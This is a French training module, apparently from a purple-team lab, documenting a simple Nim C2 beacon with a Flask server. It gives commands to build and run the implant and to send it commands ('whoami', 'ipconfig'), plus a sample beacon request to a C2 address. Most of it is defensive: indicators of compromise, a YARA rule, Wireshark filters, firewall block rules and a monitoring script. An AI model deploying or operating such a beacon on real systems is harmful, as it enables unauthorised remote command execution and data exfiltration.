# Module 5 : Simple C2 Beacon

## Vue d'ensemble

**Fichier**: `src/04_network/simple_beacon.nim` + `server/c2_server.py`
**Difficulté**: Avancé
**MITRE ATT&CK**: T1071.001 (Application Layer Protocol - Web)

### Description

Beacon C2 (Command & Control) basique permettant:
- Communication périodique avec serveur C2
- Envoi d'informations système
- Réception et exécution de commandes
- Exfiltration des résultats

**Architecture** :
```
Implant (beacon) ──[HTTP POST /beacon]──> Serveur C2 (Flask)
                 <──[Commande]────────────
                 ──[HTTP POST /result]──>
```

---

## Utilisation

### Démarrer le serveur C2

```bash
# Terminal 1 - Serveur
cd server
python c2_server.py
# Serveur écoute sur http://0.0.0.0:8080
```

### Lancer le beacon

```bash
# Terminal 2 - Beacon
nim c -d:release src/04_network/simple_beacon.nim
.\simple_beacon.exe
```

### Envoyer des commandes

```bash
# Terminal 3 - Commander
# Lister les agents
curl http://localhost:8080/agents

# Envoyer une commande
curl -X POST http://localhost:8080/command/AGENT-xxxxx -d "whoami"
curl -X POST http://localhost:8080/command/AGENT-xxxxx -d "ipconfig"
```

---

## Indicateurs de Compromission (IOCs)

**Configuration** :
- URL C2 : `http://192.168.64.1:8080`
- Intervalle : 10 secondes
- Agent ID : `AGENT-{timestamp}`

**Trafic réseau** :
```http
POST /beacon HTTP/1.1
Host: 192.168.64.1:8080
Content-Type: application/json

{
  "agent_id": "AGENT-1733145600",
  "hostname": "DESKTOP-ABC123",
  "username": "victim",
  "os": "windows",
  "timestamp": "2025-12-02 10:30:00"
}
```

**Comportement** :
- Requêtes HTTP POST périodiques (10s)
- Trafic vers port 8080
- User-Agent : `Nim httpclient`
- Processus enfants : `cmd.exe`

---

## Détection YARA

**Fichier** : `rules/05_simple_beacon.yar`

```yara
rule NimRAT_C2Beacon {
    meta:
        description = "Détecte simple_beacon.exe"
        severity = "critical"

    strings:
        $s1 = "NIMRAT - C2 Beacon Module" ascii
        $s2 = "/beacon" ascii
        $s3 = "/result" ascii
        $json1 = "agent_id" ascii
        $json2 = "hostname" ascii
        $json3 = "timestamp" ascii
        $func1 = "sendBeacon" ascii
        $func2 = "executeCommand" ascii
        $func3 = "gatherSystemInfo" ascii
        $nim = "@mnimgc.nim" ascii

    condition:
        uint16(0) == 0x5A4D and
        (any of ($s*) or (all of ($json*) and any of ($func*)) or (3 of ($func*) and $nim))
}
```

### Utilisation

```bash
yara -r rules/05_simple_beacon.yar C:\
```

### Détection réseau (Wireshark)

```
# Filter Wireshark
http.request.method == "POST" && (http.request.uri contains "/beacon" || http.request.uri contains "/result")

# Extraire avec tshark
tshark -r capture.pcap -Y 'http.request.uri contains "/beacon"'
```

---

## Contre-mesures

### Bloquer le trafic C2

```powershell
# Windows Firewall - Bloquer port 8080 sortant
New-NetFirewallRule -DisplayName "Block C2 Port 8080" `
    -Direction Outbound `
    -LocalPort 8080 `
    -Protocol TCP `
    -Action Block

# Bloquer l'IP C2
New-NetFirewallRule -DisplayName "Block C2 IP" `
    -Direction Outbound `
    -RemoteAddress "192.168.64.1" `
    -Action Block
```

### GPO - Firewall

```
Computer Configuration > Windows Settings > Security Settings >
Windows Defender Firewall > Outbound Rules

Nouvelle règle :
- Type : Port
- Protocol : TCP
- Port : 8080
- Action : Bloquer
```

### Monitoring réseau

```powershell
# Surveiller les connexions suspectes
while ($true) {
    $connections = Get-NetTCPConnection -State Established |
        Where-Object { $_.RemotePort -eq 8080 }

    foreach ($conn in $connections) {
        $process = Get-Process -Id $conn.OwningProcess
        Write-Host "[!] Connexion suspecte port 8080:" -ForegroundColor Red
        Write-Host "    Process: $($process.Name)" -ForegroundColor Yellow
        Write-Host "    Remote: $($conn.RemoteAddress)" -ForegroundColor Yellow

        # Scanner le processus avec YARA
        yara rules\05_simple_beacon.yar $process.Path
    }

    Start-Sleep -Seconds 30
}
```

---

**Référence** : [MITRE ATT&CK T1071.001](https://attack.mitre.org/techniques/T1071/001/)
